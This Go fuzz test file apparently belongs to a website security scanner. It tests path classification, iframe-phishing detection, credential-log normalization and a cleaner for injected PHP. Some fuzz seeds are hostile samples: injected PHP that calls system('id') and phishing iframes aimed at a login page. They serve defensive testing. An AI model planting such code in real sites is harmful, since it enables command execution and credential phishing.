				t.Fatalf("network %q", cidr)
			}
		}
		a, s, k, n := parseDBObjectFindingDetails("Account: alice\nSchema: shop\nKind: event\nBody:\n" + text)
		if a != "alice" || s != "shop" || k != "event" || n != "" {
			t.Fatalf("body changed object identity: %q %q %q %q", a, s, k, n)
		}
	})
}

func FuzzRequestComponents(f *testing.F) {
	for _, path := range []string{"/wp-comments-post.php", "/a%2epng", "/___proxy_subdomain_mail/", "/../", "/%zz"} {
		f.Add(path, "a=b")
	}
	f.Fuzz(func(t *testing.T, path, query string) {
		path, _, _ = strings.Cut(path, "?")
		uri := path + "?" + query
		// The scheduled scan and the log watcher must see a script however its name is encoded.
		if !PathsNameScript(RequestPaths(path+"/wp%2dlogin.ph%70/"+path), "wp-login.php") {
			t.Fatalf("encoded script name hidden by %q", path)
		}
		if isDisplayAssetProbe(path) != isDisplayAssetProbe(uri) || isCommentPost(path) != isCommentPost(uri) || IsProxiedPanelRequest(uri, true) != IsProxiedPanelRequest(path, true) || IsProxiedPanelRequest(uri, false) {
			t.Fatal("query or non-central request changed path classification")
		}
		if !slices.Equal(RequestPaths(path), RequestPaths(uri)) {
			t.Fatal("query changed the routed path")
		}
		var encoded strings.Builder
		for i := range len(path) {
			fmt.Fprintf(&encoded, "%%%02x", path[i])
		}
		if decodeURLText(encoded.String(), false) != path || decodeURLText(encoded.String(), true) != path {
			t.Fatal("escaped text was not decoded exactly once")
		}
		if !httpASNCrawlAmplified(uri+"&filter_size=1") || httpASNCrawlAmplified(path) {
			t.Fatal("filter parameter misclassified")
		}
		if officialGoogleSignInURL("https://", "accounts.google.com/gsi/"+path) != officialGoogleSignInURL("https://", "accounts.google.com/gsi/"+uri) {
			t.Fatal("query changed sign-in path")
		}
	})
}

func FuzzIframePhishing(f *testing.F) {
	f.Add("<iframe src='//login.example/' width=100%></iframe>")
	f.Add("<!-- <iframe src='https://login.example/' width=100%> -->")
	f.Fuzz(func(t *testing.T, page string) {
		page = page[:min(len(page), 3000)]
		if got := iframePhishing([]byte(page)); got != "" && !strings.Contains(strings.ToLower(page), "<iframe") {
			t.Fatalf("reported a page without an iframe: %q", got)
		}
		if iframePhishing([]byte(strings.ReplaceAll(page, "<", "&lt;"))) != "" {
			t.Fatal("escaped text treated as a frame")
		}
	})
}

func FuzzCredentialText(f *testing.F) {
	f.Add([]byte("login"))
	f.Add([]byte{0xff, 0xfe, 'a', 0})
	f.Fuzz(func(t *testing.T, b []byte) {
		if got := normalizeCredentialLogText(append([]byte{0xef, 0xbb, 0xbf}, b...)); string(got) != string(b) {
			t.Fatal("UTF-8 body changed")
		}
		if got := normalizeCredentialLogText(append([]byte{0xff, 0xfe}, b...)); !utf8.Valid(got) || len(got) > 3*(len(b)/2) {
			t.Fatal("invalid UTF-16 conversion")
		}
	})
}

func FuzzSurgicalClean(f *testing.F) {
	for _, seed := range []string{
		injectedSite("<?php get_footer();\n"),
		injectedSite("<? /* ?>\n<?php include $part; /* */\n"),
		injectedSite("<?php echo \"{$a['b']('c')}\" . <<<X\n${d}\nX;\n?>\n"),
		"<?php\necho 'site';\n?>\n<? system('id');\n",
		"<?php\nfunction a($x = ')') { include $x; }\nenum B: int { case C = 1; }\nnew class { function d() {} };\na();\n",
		"<?", "<?php ?><?=", "<?php \"{$",
	} {
		f.Add(seed)
	}
	f.Fuzz(func(t *testing.T, content string) {
		for _, view := range phpShortTagViews(content) {
			if len(view) != len(content) {
				t.Fatalf("view has %d bytes, content %d", len(view), len(content))
			}
			tailNeedsReview(view)
		}
		cleaned, removals, err := surgicalClean([]byte(content))
		if err == nil && (len(removals) == 0 || len(cleaned) == len(content)) {
			t.Fatalf("cleaned without a change: %q", cleaned)
		}
	})
}
